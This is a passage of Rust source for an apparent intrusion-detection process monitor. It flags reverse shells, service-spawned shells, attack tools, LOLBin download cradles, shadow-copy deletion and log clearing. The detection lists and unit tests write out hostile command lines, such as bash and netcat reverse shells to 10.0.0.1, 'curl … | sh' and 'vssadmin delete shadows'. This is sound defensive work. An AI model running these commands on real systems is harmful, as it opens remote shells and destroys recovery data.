//! Process monitoring: what is running, who started it, and does it look
//! like an intruder (reverse shells, shells spawned by services, attack
//! tools, execution from world-writable or deleted paths, ...).

use crate::config::Config;
use crate::util::basename;
use std::collections::HashMap;
use tripvex_common::{Finding, ProcInfo, Severity};

const SHELLS: &[&str] = &[
    "sh",
    "bash",
    "dash",
    "zsh",
    "ksh",
    "csh",
    "tcsh",
    "ash",
    "fish",
    "cmd",
    "powershell",
    "pwsh",
];

/// Internet-facing services: a shell under one of these is the textbook
/// sign of remote code execution.
const WEB_SERVICES: &[&str] = &[
    "nginx", "apache2", "httpd", "php-fpm", "php-cgi", "lighttpd", "caddy", "w3wp", "tomcat",
    "uwsgi", "gunicorn", "unicorn", "puma", "haproxy",
];
/// Other daemons that rarely have a reason to start a shell.
const OTHER_SERVICES: &[&str] = &[
    "mysqld",
    "mariadbd",
    "postgres",
    "postmaster",
    "redis-server",
    "mongod",
    "memcached",
    "named",
    "vsftpd",
    "proftpd",
    "sqlservr",
    "smbd",
    "dovecot",
    "exim4",
    "elasticsearch",
];

const TOOLS_CRITICAL: &[&str] = &[
    "xmrig",
    "xmr-stak",
    "minerd",
    "cpuminer",
    "ccminer",
    "ethminer",
    "nbminer",
    "kinsing",
    "kdevtmpfsi",
    "mimikatz",
    "meterpreter",
    "cobaltstrike",
];
const TOOLS_HIGH: &[&str] = &[
    "lazagne",
    "linpeas",
    "winpeas",
    "chisel",
    "ligolo",
    "masscan",
    "hydra",
    "sqlmap",
    "hashcat",
    "john",
    "responder",
    "bloodhound",
    "sharphound",
    "rubeus",
    "pwdump",
    "nanodump",
    "psexesvc",
    "crackmapexec",
    "nxc",
    "sliver",
];

/// Programs in places ordinary users can write to are not system services.
fn user_writable_exe(exe: &str) -> bool {
    ["/tmp/", "/var/tmp/", "/dev/shm/", "/home/", "/run/user/"]
        .iter()
        .any(|d| exe.starts_with(d))
}

fn norm_name(name: &str) -> String {
    let n = name.to_ascii_lowercase();
    n.strip_suffix(".exe").unwrap_or(&n).to_string()
}

fn matches_any(name: &str, list: &[&str]) -> bool {
    list.iter()
        .any(|s| name == *s || (s.len() >= 5 && name.starts_with(s)))
}

fn is_shell(name: &str) -> bool {
    SHELLS.contains(&name)
}

/// Java web servers run as `java` (or Commons Daemon's `jsvc`), so the
/// "tomcat" entry in `WEB_SERVICES` only matches on Windows (Tomcat9.exe).
/// Recognise Tomcat on Unix by its main class.
fn is_java_web_server(name: &str, cmdline: &str) -> bool {
    matches!(name, "java" | "jsvc") && cmdline.to_ascii_lowercase().contains("org.apache.catalina")
}

/// True when `cmd` appears in `c` as a command word followed by a space
/// (start of line, or after a separator or a path), so "nc " matches in
/// "|nc 10.0.0.1" or "/bin/nc " but not in "rsync ".
fn has_cmd(c: &str, cmd: &str) -> bool {
    let pat = format!("{} ", cmd);
    c.match_indices(&pat).any(|(i, _)| {
        c[..i]
            .chars()
            .next_back()
            .is_none_or(|b| matches!(b, ' ' | '|' | ';' | '&' | '/' | '(' | '\'' | '"' | '`'))
    })
}

/// Returns a description when the command line looks like a reverse shell.
/// `cmdline` is the raw command line: netcat's `-c`/`-e` (run a program) and
/// `-C` (send CRLF) differ only in case.
pub fn reverse_shell(name: &str, cmdline: &str) -> Option<&'static str> {
    let c = cmdline.to_ascii_lowercase();
    let has = |s: &str| c.contains(s);
    if (has("/dev/tcp/") || has("/dev/udp/")) && (has(">&") || has("<>") || has("<&")) {
        return Some("shell redirected to a /dev/tcp network socket");
    }
    let raw = |s: &str| cmdline.contains(s);
    if matches!(
        name,
        "nc" | "ncat" | "netcat" | "nc.traditional" | "nc.openbsd"
    ) && (raw(" -e ") || raw(" -c ") || has("--exec") || has("--sh-exec"))
    {
        return Some("netcat running a program for a remote peer");
    }
    if has("mkfifo") && (has_cmd(&c, "nc") || has_cmd(&c, "ncat") || has_cmd(&c, "telnet")) {
        return Some("named-pipe netcat shell");
    }
    if has("socat")
        && (has("exec:") || has("system:"))
        && (has("tcp") || has("openssl") || has("udp"))
    {
        return Some("socat bridging a program to the network");
    }
    // Interpreter one-liners: only when the process is that interpreter or a
    // shell wrapping it, so an editor or grep with these words is ignored.
    let runs = |interp: &str| has(interp) && (name.starts_with(interp) || is_shell(name));
    if runs("python")
        && has("socket")
        && (has("subprocess") || has("pty.spawn") || has("dup2") || has("/bin/sh"))
    {
        return Some("python socket shell one-liner");
    }
    if runs("perl") && has("socket") && (has("exec") || has("open(stdin")) {
        return Some("perl socket shell one-liner");
    }
    if runs("php") && has("fsockopen") {
        return Some("php socket shell one-liner");
    }
    if runs("ruby") && has("tcpsocket") {
        return Some("ruby socket shell one-liner");
    }
    if has("net.sockets.tcpclient") {
        return Some("PowerShell TCP client shell");
    }
    None
}

/// Returns a description when the command line abuses a built-in tool to
/// download or run code.
pub fn lolbin(name: &str, c: &str) -> Option<&'static str> {
    let has = |s: &str| c.contains(s);
    match name {
        "powershell" | "pwsh" => {
            if has(" -enc") || has("-encodedcommand") || has("frombase64string") {
                return Some("PowerShell running an encoded command");
            }
            if has("downloadstring")
                || has("downloadfile")
                || (has("invoke-webrequest") && has("iex"))
            {
                return Some("PowerShell download cradle");
            }
        }
        "certutil" if has("-urlcache") || has("-decode") => {
            return Some("certutil used to fetch or decode a payload")
        }
        "mshta" if has("http") || has("javascript:") || has("vbscript:") => {
            return Some("mshta running remote script")
        }
        "regsvr32" if has("/i:http") || has("scrobj") => {
            return Some("regsvr32 scriptlet execution")
        }
        "rundll32" if has("javascript:") => return Some("rundll32 running script"),
        "bitsadmin" if has("/transfer") => return Some("bitsadmin download"),
        _ => {}
    }
    if is_shell(name) || name == "curl" || name == "wget" {
        let pipe_to_shell = has("| sh") || has("|sh") || has("| bash") || has("|bash");
        if (has("curl ") || has("wget ")) && pipe_to_shell {
            return Some("download piped straight into a shell");
        }
        if has("base64 -d") && pipe_to_shell {
            return Some("base64-decoded payload piped into a shell");
        }
    }
    None
}

fn ransomware_prep(c: &str) -> Option<&'static str> {
    let has = |s: &str| c.contains(s);
    if has("vssadmin") && has("delete") && has("shadows") {
        return Some("deleting volume shadow copies");
    }
    if has("wmic") && has("shadowcopy") && has("delete") {
        return Some("deleting volume shadow copies");
    }
    if has("wbadmin") && has("delete") && has("catalog") {
        return Some("deleting the backup catalog");
    }
    if has("bcdedit") && has("recoveryenabled") && has(" no") {
        return Some("disabling Windows recovery");
    }
    None
}

fn suspicious_path(exe: &str) -> Option<Severity> {
    let e = exe.to_ascii_lowercase();
    if cfg!(windows) {
        for p in [
            "\\users\\public\\",
            "\\windows\\temp\\",
            "\\$recycle.bin\\",
            "\\perflogs\\",
        ] {
            if e.contains(p) {
                return Some(Severity::High);
            }
        }
        if e.contains("\\appdata\\local\\temp\\") {
            return Some(Severity::Medium);
        }
        return None;
    }
    for p in [
        "/tmp/",
        "/var/tmp/",
        "/dev/shm/",
        "/run/shm/",
        "/private/tmp/",
        "/private/var/tmp/",
        "/users/shared/",
    ] {
        if e.starts_with(p) {
            return Some(Severity::High);
        }
    }
    None
}

fn base(rule: &str, sev: Severity, title: String, p: &ProcInfo) -> Finding {
    Finding::new(rule, sev, title)
        .key(format!("{}|{}", p.pid, p.start))
        .ev("pid", p.pid)
        .ev("ppid", p.ppid)
        .ev("process", &p.name)
        .ev("exe", &p.exe)
        .ev("cmdline", crate::util::clip(&p.cmdline, 1000))
        .ev("user", &p.user)
}

/// Evaluate every process rule against one process. Pure, so it is testable.
pub fn evaluate(p: &ProcInfo, ancestors: &[&ProcInfo], cfg: &Config) -> Vec<Finding> {
    let mut out = Vec::new();
    let name = norm_name(&p.name);
    if cfg.allow.process_names.iter().any(|n| norm_name(n) == name)
        || (!p.exe.is_empty()
            && cfg
                .allow
                .process_paths
                .iter()
                .any(|pre| p.exe.starts_with(pre.as_str())))
    {
        return out;
    }
    let c = p.cmdline.to_ascii_lowercase();

    if let Some(why) = reverse_shell(&name, &p.cmdline) {
        out.push(
            base("proc.reverse_shell", Severity::Critical, format!("Reverse shell: {} (pid {})", p.name, p.pid), p)
                .detail(format!("Command line matches a reverse-shell pattern: {}. This hands an interactive shell to a remote machine.", why)),
        );
    }

    if is_shell(&name) {
        for a in ancestors.iter().take(2) {
            let an = norm_name(&a.name);
            let extra = cfg.detect.service_names.iter().any(|s| norm_name(s) == an);
            let web =
                extra || matches_any(&an, WEB_SERVICES) || is_java_web_server(&an, &a.cmdline);
            // Anyone can name a program of their own "nginx".
            if !extra && user_writable_exe(&a.exe) {
                continue;
            }
            if web || matches_any(&an, OTHER_SERVICES) {
                let sev = if web {
                    Severity::Critical
                } else {
                    Severity::High
                };
                out.push(
                    base("proc.service_shell", sev, format!("{} spawned a shell: {} (pid {})", a.name, p.name, p.pid), p)
                        .detail(format!(
                            "The service process '{}' (pid {}) started the shell '{}'. Network services do not normally start shells; this usually means remote code execution or a web shell.",
                            a.name, a.pid, p.name
                        ))
                        .ev("service", &a.name)
                        .ev("service_pid", a.pid)
                        .ev("service_cmdline", crate::util::clip(&a.cmdline, 300)),
                );
                break;
            }
        }
    }

    let tool_name = norm_name(basename(&p.exe));
    let extra_bad = cfg.detect.bad_process_names.iter().any(|b| {
        let b = norm_name(b);
        b == name || b == tool_name
    });
    if extra_bad
        || matches_any(&name, TOOLS_CRITICAL)
        || matches_any(&tool_name, TOOLS_CRITICAL)
        || c.contains("stratum+tcp://")
        || c.contains("stratum+ssl://")
    {
        out.push(
            base("proc.attack_tool", Severity::Critical, format!("Known malicious tool running: {} (pid {})", p.name, p.pid), p)
                .detail("The process name or command line matches a known cryptominer, credential dumper or implant."),
        );
    } else if matches_any(&name, TOOLS_HIGH) || matches_any(&tool_name, TOOLS_HIGH) {
        out.push(
            base(
                "proc.attack_tool",
                Severity::High,
                format!(
                    "Offensive security tool running: {} (pid {})",
                    p.name, p.pid
                ),
                p,
            )
            .detail("The process name matches a well-known offensive security tool."),
        );
    }

    if let Some(why) = ransomware_prep(&c) {
        out.push(
            base(
                "proc.ransomware_prep",
                Severity::Critical,
                format!("Recovery sabotage: {} (pid {})", p.name, p.pid),
                p,
            )
            .detail(format!(
                "Command line is {}. Ransomware does this right before encrypting.",
                why
            )),
        );
    }
    if c.contains("wevtutil") && (c.contains(" cl ") || c.contains("clear-log")) {
        out.push(
            base(
                "log.cleared",
                Severity::Critical,
                format!("Event log being cleared by {} (pid {})", p.name, p.pid),
                p,
            )
            .detail("A process is clearing Windows event logs, which destroys the evidence trail."),
        );
    }
    if let Some(why) = lolbin(&name, &c) {
        out.push(
            base(
                "proc.lolbin",
                Severity::High,
                format!("Suspicious use of {} (pid {})", p.name, p.pid),
                p,
            )
            .detail(format!(
                "{}. Built-in tools are abused this way to fetch and run attacker code.",
                why
            )),
        );
    }

    if !p.exe.is_empty() {
        if p.exe.starts_with("/memfd:") {
            // A memfd always reads "(deleted)", so it is judged here only.
            // runc re-executes itself from one on every container start.
            if !p.exe.contains("runc") {
                out.push(
                    base("proc.fileless", Severity::High, format!("Fileless execution: {} (pid {})", p.name, p.pid), p)
                        .detail("The process runs from an anonymous in-memory file (memfd), a technique for leaving no binary on disk."),
                );
            }
        } else if p.exe.ends_with(" (deleted)") {
            let system = ["/usr/", "/bin/", "/sbin/", "/lib", "/opt/", "/snap/"]
                .iter()
                .any(|d| p.exe.starts_with(d));
            if !system {
                out.push(
                    base("proc.deleted_exe", Severity::High, format!("Running from a deleted binary: {} (pid {})", p.name, p.pid), p)
                        .detail("The executable was deleted from disk after it started and it does not live in a system directory. Malware commonly deletes itself after launch."),
                );
            }
        }
        if let Some(sev) = suspicious_path(&p.exe) {
            out.push(
                base("proc.suspicious_path", sev, format!("Program running from a temp location: {}", p.exe), p)
                    .detail("The executable lives in a world-writable or temporary directory, where dropped payloads typically land."),
            );
        }
    }
    out
}

#[derive(Default)]
pub struct ProcMon {
    /// (pid, start) -> the program it was running when last looked at. A
    /// process can wait and then exec something else.
    seen: HashMap<(u32, u64), Option<Program>>,
}

/// The program a process is running: the file itself (device, inode) and the
/// process name. Not its path, which also changes when a package upgrade
/// replaces the file under a running process.
type Program = (u64, u64, String);

#[cfg(target_os = "linux")]
fn program(p: &ProcInfo) -> Option<Program> {
    let path = std::ffi::CString::new(format!("/proc/{}/exe", p.pid)).ok()?;
    // What the kernel knows already, without asking a file server: a program
    // on a dead network mount must not hang the scan.
    // SAFETY: an all-zero statx is valid, and the call only writes to it.
    let mut st: libc::statx = unsafe { std::mem::zeroed() };
    // SAFETY: a NUL-terminated path and a valid out pointer.
    // (The system call itself: where the kernel lacks it, musl's wrapper
    // tries something else and returns an unrelated error.)
    let rc = unsafe {
        libc::syscall(
            libc::SYS_statx,
            libc::AT_FDCWD,
            path.as_ptr(),
            libc::AT_STATX_DONT_SYNC,
            libc::STATX_INO,
            &mut st as *mut libc::statx,
        )
    };
    if rc != 0 {
        // Before Linux 4.11, or where a filter refuses it: go by the path.
        // Otherwise (a zombie) nothing is known, and nothing has changed.
        let e = std::io::Error::last_os_error().raw_os_error();
        if !matches!(e, Some(libc::ENOSYS) | Some(libc::EPERM)) {
            return None;
        }
        let exe = std::fs::read_link(format!("/proc/{}/exe", p.pid)).ok()?;
        return Some(program_by_path(&exe.to_string_lossy(), &p.name));
    }
    let dev = (u64::from(st.stx_dev_major) << 32) | u64::from(st.stx_dev_minor);
    Some((dev, st.stx_ino, norm_name(&p.name)))
}

/// The program by its path; a file replaced under it is still the same.
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
fn program_by_path(exe: &str, name: &str) -> Program {
    use std::hash::{Hash, Hasher};
    let exe = exe
        .trim_end_matches(" (deleted)")
        .trim_end_matches(".dpkg-tmp");
    let mut h = std::collections::hash_map::DefaultHasher::new();
    exe.hash(&mut h);
    (u64::MAX, h.finish(), norm_name(name))
}

#[cfg(not(target_os = "linux"))]
fn program(_p: &ProcInfo) -> Option<Program> {
    None
}

impl ProcMon {
    /// Evaluate processes that appeared since the previous pass.
    pub fn scan(&mut self, cfg: &Config, procs: &mut [ProcInfo]) -> Vec<Finding> {
        self.scan_with(cfg, procs, program)
    }

    fn scan_with(
        &mut self,
        cfg: &Config,
        procs: &mut [ProcInfo],
        program: impl Fn(&ProcInfo) -> Option<Program>,
    ) -> Vec<Finding> {
        let me = std::process::id();
        let mut out = Vec::new();
        let mut now = HashMap::with_capacity(procs.len());
        let mut fresh = Vec::new();
        for (i, p) in procs.iter().enumerate() {
            let id = (p.pid, p.start);
            let new = program(p);
            let old = self.seen.get(&id);
            let known = match (old, &new) {
                (None, _) => false,
                (Some(Some(o)), Some(n)) => o == n,
                _ => true,
            };
            let keep = new.or_else(|| old.cloned().flatten());
            now.insert(id, keep);
            if !known && p.pid != me && p.ppid != me {
                fresh.push(i);
            }
        }
        for &i in &fresh {
            fill_cmdline(&mut procs[i]);
        }
        let by_pid: HashMap<u32, &ProcInfo> = procs.iter().map(|p| (p.pid, p)).collect();
        for &i in &fresh {
            let p = &procs[i];
            let mut ancestors = Vec::new();
            let mut cur = p.ppid;
            for _ in 0..3 {
                match by_pid.get(&cur) {
                    Some(a) if a.pid != p.pid && a.pid != 0 => {
                        ancestors.push(*a);
                        cur = a.ppid;
                    }
                    _ => break,
                }
            }
            if ancestors.iter().any(|a| a.pid == me) {
                continue;
            }
            out.extend(evaluate(p, &ancestors, cfg));
        }
        self.seen = now;
        out
    }
}

/// On Windows the process snapshot has no command line; fetch it for the
/// handful of program names whose arguments matter.
#[cfg(windows)]
fn fill_cmdline(p: &mut ProcInfo) {
    const INTERESTING: &[&str] = &[
        "powershell",
        "pwsh",
        "cmd",
        "certutil",
        "mshta",
        "regsvr32",
        "rundll32",
        "bitsadmin",
        "vssadmin",
        "wbadmin",
        "bcdedit",
        "wmic",
        "wevtutil",
        "wscript",
        "cscript",
    ];
    if !p.cmdline.is_empty() || !INTERESTING.contains(&norm_name(&p.name).as_str()) {
        return;
    }
    let script = format!(
        "(Get-WmiObject Win32_Process -Filter \"ProcessId={}\").CommandLine",
        p.pid
    );
    if let Some(o) = crate::util::run_cmd(
        "powershell",
        &["-NoProfile", "-NonInteractive", "-Command", &script],
        std::time::Duration::from_secs(8),
    ) {
        p.cmdline = o.stdout.trim().to_string();
    }
}

#[cfg(not(windows))]
fn fill_cmdline(_p: &mut ProcInfo) {}

// ---------------------------------------------------------------- listing

#[cfg(target_os = "linux")]
pub fn list() -> Vec<ProcInfo> {
    use std::os::unix::fs::MetadataExt;
    let users = crate::detect::accounts::uid_names();
    let mut out = Vec::new();
    let Ok(rd) = std::fs::read_dir("/proc") else {
        return out;
    };
    let own_ns = std::fs::read_link("/proc/self/ns/pid").ok();
    let own_user_ns = std::fs::read_link("/proc/self/ns/user").ok();
    for e in rd.flatten() {
        let fname = e.file_name();
        let Some(pid) = fname.to_str().and_then(|s| s.parse::<u32>().ok()) else {
            continue;
        };
        let dir = e.path();
        let Some(stat) = crate::util::read_lossy(dir.join("stat")) else {
            continue;
        };
        let Some((name, ppid, start)) = parse_stat(&stat) else {
            continue;
        };
        // Capped: a process can make its own command line gigabytes long.
        let cmdline = crate::util::read_capped(dir.join("cmdline"), 16_384)
            .map(|b| {
                let s: String = String::from_utf8_lossy(&b)
                    .chars()
                    .map(|c| if c == '\0' { ' ' } else { c })
                    .collect();
                crate::util::clip(s.trim(), 4096)
            })
            .unwrap_or_default();
        let exe = std::fs::read_link(dir.join("exe"))
            .map(|p| p.to_string_lossy().to_string())
            .unwrap_or_default();
        let user = std::fs::metadata(&dir)
            .map(|m| {
                // A container's uids are not this host's accounts: naming
                // one would lock an unrelated host account.
                let ns = std::fs::read_link(dir.join("ns/pid")).ok();
                // With a user namespace of its own (rootless, unshare) the
                // uid seen here is the real host account.
                let uns = std::fs::read_link(dir.join("ns/user")).ok();
                if ns.is_some() && own_ns.is_some() && ns != own_ns && uns == own_user_ns {
                    return format!("container-uid:{}", m.uid());
                }
                users
                    .get(&m.uid())
                    .cloned()
                    .unwrap_or_else(|| m.uid().to_string())
            })
            .unwrap_or_default();
        out.push(ProcInfo {
            pid,
            ppid,
            name,
            exe,
            cmdline,
            user,
            start,
        });
    }
    out
}

/// Parse `/proc/<pid>/stat` into (comm, ppid, starttime).
#[cfg_attr(not(target_os = "linux"), allow(dead_code))]
pub fn parse_stat(stat: &str) -> Option<(String, u32, u64)> {
    let open = stat.find('(')?;
    let close = stat.rfind(')')?;
    let name = stat.get(open + 1..close)?.to_string();
    let rest: Vec<&str> = stat.get(close + 1..)?.split_whitespace().collect();
    let ppid = rest.get(1)?.parse().ok()?;
    let start = rest.get(19).and_then(|s| s.parse().ok()).unwrap_or(0);
    Some((name, ppid, start))
}

#[cfg(target_os = "macos")]
pub fn list() -> Vec<ProcInfo> {
    let mut out = Vec::new();
    let Some(a) = crate::util::cmd_stdout("/bin/ps", &["-axww", "-o", "pid=,ppid=,user=,comm="])
    else {
        return out;
    };
    let mut args: std::collections::HashMap<u32, String> = std::collections::HashMap::new();
    if let Some(b) = crate::util::cmd_stdout("/bin/ps", &["-axww", "-o", "pid=,args="]) {
        for l in b.lines() {
            let l = l.trim_start();
            if let Some((pid, rest)) = l.split_once(char::is_whitespace) {
                if let Ok(pid) = pid.parse() {
                    args.insert(pid, crate::util::clip(rest.trim(), 4096));
                }
            }
        }
    }
    for l in a.lines() {
        let mut it = l.split_whitespace();
        let (Some(pid), Some(ppid), Some(user)) = (it.next(), it.next(), it.next()) else {
            continue;
        };
        let (Ok(pid), Ok(ppid)) = (pid.parse::<u32>(), ppid.parse::<u32>()) else {
            continue;
        };
        let exe = it.collect::<Vec<_>>().join(" ");
        out.push(ProcInfo {
            pid,
            ppid,
            name: basename(&exe).to_string(),
            cmdline: args.remove(&pid).unwrap_or_default(),
            exe,
            user: user.to_string(),
            start: 0,
        });
    }
    out
}

#[cfg(windows)]
pub fn list() -> Vec<ProcInfo> {
    use windows_sys::Win32::Foundation::{CloseHandle, INVALID_HANDLE_VALUE};
    use windows_sys::Win32::System::Diagnostics::ToolHelp::{
        CreateToolhelp32Snapshot, Process32FirstW, Process32NextW, PROCESSENTRY32W,
        TH32CS_SNAPPROCESS,
    };
    use windows_sys::Win32::System::Threading::{
        OpenProcess, QueryFullProcessImageNameW, PROCESS_QUERY_LIMITED_INFORMATION,
    };
    let mut out = Vec::new();
    // SAFETY: plain Win32 calls; every buffer is sized as documented and the
    // handles are closed before returning.
    unsafe {
        let snap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
        if snap == INVALID_HANDLE_VALUE {
            return out;
        }
        let mut e: PROCESSENTRY32W = std::mem::zeroed();
        e.dwSize = std::mem::size_of::<PROCESSENTRY32W>() as u32;
        if Process32FirstW(snap, &mut e) != 0 {
            loop {
                let len = e
                    .szExeFile
                    .iter()
                    .position(|&c| c == 0)
                    .unwrap_or(e.szExeFile.len());
                let name = String::from_utf16_lossy(&e.szExeFile[..len]);
                let mut exe = String::new();
                let h = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, 0, e.th32ProcessID);
                if !h.is_null() {
                    let mut buf = [0u16; 1024];
                    let mut n = buf.len() as u32;
                    if QueryFullProcessImageNameW(h, 0, buf.as_mut_ptr(), &mut n) != 0 {
                        exe = String::from_utf16_lossy(&buf[..n as usize]);
                    }
                    CloseHandle(h);
                }
                out.push(ProcInfo {
                    pid: e.th32ProcessID,
                    ppid: e.th32ParentProcessID,
                    name,
                    exe,
                    cmdline: String::new(),
                    user: String::new(),
                    start: 0,
                });
                if Process32NextW(snap, &mut e) == 0 {
                    break;
                }
            }
        }
        CloseHandle(snap);
    }
    out
}

#[cfg(not(any(target_os = "linux", target_os = "macos", windows)))]
pub fn list() -> Vec<ProcInfo> {
    Vec::new()
}

#[cfg(test)]
mod tests {
    use super::*;

    fn p(pid: u32, ppid: u32, name: &str, exe: &str, cmd: &str) -> ProcInfo {
        ProcInfo {
            pid,
            ppid,
            name: name.into(),
            exe: exe.into(),
            cmdline: cmd.into(),
            user: "www-data".into(),
            start: 1,
        }
    }
    fn rules(f: &[Finding]) -> Vec<&str> {
        f.iter().map(|f| f.rule.as_str()).collect()
    }

    /// Forking early and calling exec only after the next pass must not hide
    /// what was executed. But a package upgrade, or the process having
    /// exited, must not raise what was known all along.
    #[test]
    fn a_late_exec_is_looked_at_again_and_nothing_else_is() {
        let cfg = Config::default();
        let mut m = ProcMon::default();
        let web = p(10, 1, "nginx", "/usr/sbin/nginx", "nginx: worker");
        let child = p(11, 10, "nginx", "/usr/sbin/nginx", "nginx: worker");
        let nginx = |_: &ProcInfo| Some((1, 100, "nginx".to_string()));
        assert!(m
            .scan_with(&cfg, &mut [web.clone(), child], nginx)
            .is_empty());
        let sh = |p: &ProcInfo| match p.pid {
            11 => Some((1, 200, "sh".to_string())),
            _ => Some((1, 100, "nginx".to_string())),
        };
        let execd = p(11, 10, "sh", "/bin/dash", "sh -c id");
        let f = m.scan_with(&cfg, &mut [web.clone(), execd.clone()], sh);
        assert!(rules(&f).contains(&"proc.service_shell"), "{:?}", f);
        let quiet = |m: &mut ProcMon, q: ProcInfo, gone: bool| {
            let id = |p: &ProcInfo| if gone { None } else { sh(p) };
            let f = m.scan_with(&cfg, &mut [web.clone(), q], id);
            assert!(f.is_empty(), "{:?}", f);
        };
        quiet(&mut m, execd.clone(), false);
        // dash was upgraded under it; it has exited; and back again.
        quiet(
            &mut m,
            p(11, 10, "sh", "/bin/dash (deleted)", "sh -c id"),
            false,
        );
        quiet(&mut m, p(11, 10, "sh", "", ""), true);
        quiet(&mut m, execd.clone(), false);
        // Unreadable for one pass, then something else: still noticed.
        quiet(&mut m, execd.clone(), true);
        let other = |p: &ProcInfo| Some((1, p.pid as u64 + 900, norm_name(&p.name)));
        let f = m.scan_with(&cfg, &mut [web.clone(), execd], other);
        assert!(rules(&f).contains(&"proc.service_shell"), "{:?}", f);
    }

    #[test]
    fn programs_by_path_survive_upgrades() {
        let a = program_by_path("/usr/bin/dash", "sh");
        for same in [
            "/usr/bin/dash (deleted)",
            "/usr/bin/dash.dpkg-tmp (deleted)",
        ] {
            assert_eq!(program_by_path(same, "sh"), a);
        }
        assert_ne!(program_by_path("/usr/bin/bash", "sh"), a);
        assert_ne!(program_by_path("/usr/bin/dash", "x"), a);
    }

    #[cfg(target_os = "linux")]
    #[test]
    fn a_running_program_is_recognised() {
        let me = p(std::process::id(), 1, "x", "", "");
        assert!(program(&me).is_some());
        assert_eq!(program(&me), program(&me));
        assert!(program(&p(u32::MAX, 1, "x", "", "")).is_none());
    }

    #[test]
    fn a_users_own_nginx_is_not_a_service_unless_listed() {
        let mut cfg = Config::default();
        let sh = p(11, 10, "sh", "/bin/sh", "sh");
        let mine = p(10, 1, "nginx", "/home/bob/nginx", "nginx");
        let real = p(10, 1, "nginx", "/usr/sbin/nginx", "nginx: worker");
        assert!(evaluate(&sh, &[&mine], &cfg).is_empty());
        assert!(rules(&evaluate(&sh, &[&real], &cfg)).contains(&"proc.service_shell"));
        // A service the admin named counts wherever it is installed.
        cfg.detect.service_names = vec!["myapp".into()];
        let app = p(10, 1, "myapp", "/home/deploy/myapp", "myapp");
        assert!(rules(&evaluate(&sh, &[&app], &cfg)).contains(&"proc.service_shell"));
    }

    #[test]
    fn reverse_shells() {
        let cfg = Config::default();
        for cmd in [
            "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
            "nc -e /bin/sh 10.0.0.1 4444",
            "python3 -c import socket,subprocess,os;s=socket.socket();os.dup2(s.fileno(),0)",
            "socat exec:'bash -li',pty tcp:10.0.0.1:4444",
            "sh -c rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|sh -i 2>&1|nc 10.0.0.1 1234 >/tmp/f",
        ] {
            let name = cmd.split(' ').next().unwrap();
            let f = evaluate(&p(10, 1, name, "/usr/bin/x", cmd), &[], &cfg);
            assert!(
                rules(&f).contains(&"proc.reverse_shell"),
                "should flag: {}",
                cmd
            );
            assert_eq!(f[0].severity, Severity::Critical);
        }
        // A plain port probe is not a reverse shell.
        let f = evaluate(
            &p(10, 1, "bash", "/bin/bash", "bash -c </dev/tcp/127.0.0.1/80"),
            &[],
            &cfg,
        );
        assert!(f.is_empty(), "{:?}", f);
        let f = evaluate(&p(10, 1, "nc", "/usr/bin/nc", "nc -zv host 22"), &[], &cfg);
        assert!(f.is_empty());
        // Mentioning the words is not running them.
        let f = evaluate(
            &p(
                10,
                1,
                "vim",
                "/usr/bin/vim",
                "vim python socket subprocess notes",
            ),
            &[],
            &cfg,
        );
        assert!(f.is_empty());
    }

    #[test]
    fn service_shell() {
        let cfg = Config::default();
        let nginx = p(5, 1, "nginx", "/usr/sbin/nginx", "nginx: worker process");
        let pg = p(6, 1, "postgres", "/usr/bin/postgres", "postgres");
        let sshd = p(7, 1, "sshd", "/usr/sbin/sshd", "sshd: alice@pts/0");
        let sh = p(10, 5, "sh", "/bin/sh", "sh -c id");
        let f = evaluate(&sh, &[&nginx], &cfg);
        assert_eq!(rules(&f), vec!["proc.service_shell"]);
        assert_eq!(f[0].severity, Severity::Critical);
        assert_eq!(evaluate(&sh, &[&pg], &cfg)[0].severity, Severity::High);
        assert!(
            evaluate(&sh, &[&sshd], &cfg).is_empty(),
            "shell under sshd is normal"
        );
        // php-fpm8.1 style versioned names match by prefix.
        let fpm = p(
            8,
            1,
            "php-fpm8.1",
            "/usr/sbin/php-fpm8.1",
            "php-fpm: pool www",
        );
        assert_eq!(
            rules(&evaluate(&sh, &[&fpm], &cfg)),
            vec!["proc.service_shell"]
        );
    }

    #[test]
    fn tools_paths_and_allowlist() {
        let mut cfg = Config::default();
        let f = evaluate(
            &p(
                10,
                1,
                "xmrig",
                "/tmp/xmrig",
                "./xmrig -o stratum+tcp://pool:3333",
            ),
            &[],
            &cfg,
        );
        let r = rules(&f);
        assert!(r.contains(&"proc.attack_tool"));
        if !cfg!(windows) {
            assert!(r.contains(&"proc.suspicious_path"));
        }
        let f = evaluate(&p(11, 1, "kworker", "/dev/shm/.x (deleted)", ""), &[], &cfg);
        assert!(rules(&f).contains(&"proc.deleted_exe"));
        let f = evaluate(&p(12, 1, "sshd", "/usr/sbin/sshd (deleted)", ""), &[], &cfg);
        assert!(f.is_empty(), "upgraded system binaries are not flagged");
        let f = evaluate(&p(13, 1, "john", "/usr/bin/john", "john hashes"), &[], &cfg);
        assert_eq!(f[0].severity, Severity::High);
        assert!(evaluate(
            &p(14, 1, "johnny-app", "/usr/bin/johnny-app", ""),
            &[],
            &cfg
        )
        .is_empty());
        cfg.allow.process_names.push("xmrig".into());
        assert!(evaluate(&p(10, 1, "xmrig", "/tmp/xmrig", ""), &[], &cfg).is_empty());
    }

    #[test]
    fn windows_patterns() {
        let cfg = Config::default();
        let f = evaluate(
            &p(
                1,
                0,
                "powershell.exe",
                "",
                "powershell.exe -nop -w hidden -enc SQBFAFgA",
            ),
            &[],
            &cfg,
        );
        assert_eq!(rules(&f), vec!["proc.lolbin"]);
        let f = evaluate(
            &p(
                1,
                0,
                "vssadmin.exe",
                "",
                "vssadmin.exe delete shadows /all /quiet",
            ),
            &[],
            &cfg,
        );
        assert_eq!(rules(&f), vec!["proc.ransomware_prep"]);
        let f = evaluate(
            &p(1, 0, "wevtutil.exe", "", "wevtutil.exe cl Security"),
            &[],
            &cfg,
        );
        assert_eq!(rules(&f), vec!["log.cleared"]);
        let f = evaluate(
            &p(1, 0, "sh", "/bin/sh", "sh -c curl http://x/a.sh | sh"),
            &[],
            &cfg,
        );
        assert_eq!(rules(&f), vec!["proc.lolbin"]);
    }

    #[test]
    fn stat_parsing() {
        let s = "1234 (my (odd) name) S 1 1234 1234 0 -1 4194560 100 0 0 0 1 2 0 0 20 0 1 0 98765 1000000 200 18446744073709551615 0 0 0";
        let (name, ppid, start) = parse_stat(s).unwrap();
